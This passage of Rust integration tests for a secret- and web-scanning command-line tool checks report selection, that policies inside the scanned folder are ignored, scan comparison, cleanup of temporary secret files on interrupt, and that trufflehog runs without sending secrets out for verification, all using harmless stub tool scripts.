    fn report_uses_the_scan_of_the_given_folder() {
        let machine = Machine::new(&[("gitleaks", &gitleaks_finds("config.py"))]);
        machine.scan("1", &[]).success();
        std::fs::create_dir(machine.path("other")).unwrap();
        std::fs::write(machine.path("bin/gitleaks"), GITLEAKS_FINDS_NOTHING).unwrap();
        machine
            .run(&["scan", "other", "--layers", "1", "--output-dir", "out"])
            .success();

        let report =
            |args: &[&str]| machine.run(&[&["report", "--output-dir", "again"], args].concat());
        report(&["code"])
            .success()
            .stdout(predicate::str::contains("Findings: 1"));
        // Without a folder: the last scan, with the folder it was really about
        report(&[])
            .success()
            .stdout(predicate::str::contains("Findings: 0"))
            .stdout(predicate::str::is_match("Target: .*/other\n").unwrap());
        report(&["home"])
            .failure()
            .stderr(predicate::str::contains("No saved scan of 'home'"));
    }

    #[test]
    fn policies_in_the_scanned_folder_are_not_used() {
        const HIDE_ALL: &str = r#"package apeguard
import rego.v1
policy_actions contains entry if {
    some f in input.findings
    entry := {"finding_id": f.id, "action": "block", "reason": "x"}
}
"#;
        let machine = Machine::new(&[("gitleaks", &gitleaks_finds("config.py"))]);
        let add_policy = |folder: &str| {
            let folder = machine.path(folder).join(".apeguard/policies");
            std::fs::create_dir_all(&folder).unwrap();
            std::fs::write(folder.join("hide.rego"), HIDE_ALL).unwrap();
        };
        // The current folder, which is the scanned one for most people
        add_policy("");
        machine.scan("1", &["--ci", "--policy"]).code(1);
        // An older `init` wrote the relative folder into the user's config file
        let config = "policy:\n  enabled: true\n  policy_dir: .apeguard/policies\n";
        std::fs::write(machine.path("home/.apeguard.yaml"), config).unwrap();
        machine.scan("1", &["--ci"]).code(1);

        let chosen = ["--ci", "--policy-dir", ".apeguard/policies"];
        machine.scan("1", &chosen).success();
        add_policy("home");
        machine.scan("1", &["--ci"]).success();
        // A config file elsewhere that names no folder: still the one in home
        std::fs::write(machine.path("bin/my.yaml"), "policy:\n  enabled: true\n").unwrap();
        let elsewhere = ["--ci", "--config", "bin/my.yaml"];
        machine.scan("1", &elsewhere).success();
    }

    #[test]
    fn a_missing_config_file_is_an_error() {
        let machine = Machine::new(&[]);
        machine
            .run(&["--config", "typo.yaml", "config", "validate"])
            .code(1)
            .stderr(predicate::str::contains(
                "can't read the config file 'typo.yaml'",
            ));
    }

    #[test]
    fn nuclei_findings_reach_the_report() {
        const NUCLEI: &str = r#"#!/bin/sh
[ "$1" = -version ] && exit 0
case " $* " in *" -jsonl "*) ;; *) echo "flag provided but not defined" >&2; exit 2 ;; esac
echo '{"template-id":"t","info":{"name":"n","severity":"high"},"host":"h","matched-at":"https://example.com/test/a"}'
echo '{"template-id":"t","info":{"name":"n","severity":"high"},"host":"h","matched-at":"https://example.com/test/b"}'
"#;
        let machine = Machine::new(&[("nuclei", NUCLEI)]);
        machine
            .scan("5", &["--web", "https://example.com", "--ci"])
            .code(1);
        assert_eq!(found(&machine), 2);
    }

    #[test]
    fn compare_finds_no_difference_when_nothing_changed() {
        let machine = Machine::new(&[("gitleaks", &gitleaks_finds("config.py"))]);
        let scan_id = || {
            machine.scan("1", &[]).success();
            let id = &machine.report()["summary"]["scan_id"];
            id.as_str().unwrap().to_string()
        };
        let (first, second) = (scan_id(), scan_id());
        std::fs::write(machine.path("bin/gitleaks"), gitleaks_finds("other.py")).unwrap();
        let third = scan_id();
        machine
            .run(&["compare", &first, &second])
            .success()
            .stdout(predicate::str::contains("No differences found"));
        machine
            .run(&["compare", &second, &third])
            .success()
            .stdout(predicate::str::contains("Added:   1"))
            .stdout(predicate::str::contains("Removed: 1"));
    }

    #[test]
    fn stopping_a_scan_removes_the_secrets() {
        const SLOW: &str = r#"#!/bin/sh
[ "$1" = version ] && exit 0
while [ $# -gt 0 ]; do [ "$1" = --report-path ] && echo made-up-secret-value >"$2"; shift; done
/bin/sleep 20
"#;
        let machine = Machine::new(&[("gitleaks", SLOW)]);
        std::fs::create_dir(machine.path("tmp")).unwrap();
        let mut scan = std::process::Command::new(assert_cmd::cargo::cargo_bin(BINARY))
            .current_dir(machine.dir.path())
            .env(
                "PATH",
                format!("{}:/usr/bin", machine.path("bin").display()),
            )
            .env("HOME", machine.path("home"))
            .env("TMPDIR", machine.path("tmp"))
            .args(["scan", "code", "--layers", "1", "--quiet"])
            .spawn()
            .unwrap();
        let has_secret = || machine.all_text("tmp").contains("made-up-secret-value");
        for _ in 0..100 {
            if has_secret() {
                break;
            }
            std::thread::sleep(std::time::Duration::from_millis(100));
        }
        assert!(has_secret(), "the scan started");
        std::process::Command::new("/bin/kill")
            .arg(scan.id().to_string())
            .status()
            .unwrap();
        assert_eq!(scan.wait().unwrap().code(), Some(130));
        let left = std::fs::read_dir(machine.path("tmp")).unwrap().count();
        assert_eq!(left, 0);
    }

    #[test]
    fn trufflehog_does_not_send_secrets_to_check_them() {
        const TRUFFLEHOG: &str = "#!/bin/sh\necho \"$*\" >>called\n";
        let machine = Machine::new(&[("trufflehog", TRUFFLEHOG)]);
        machine.scan("1", &["--ci"]).success();
        let called = std::fs::read_to_string(machine.path("called")).unwrap();
        assert!(called.contains("--no-verification"), "{called}");
    }
}
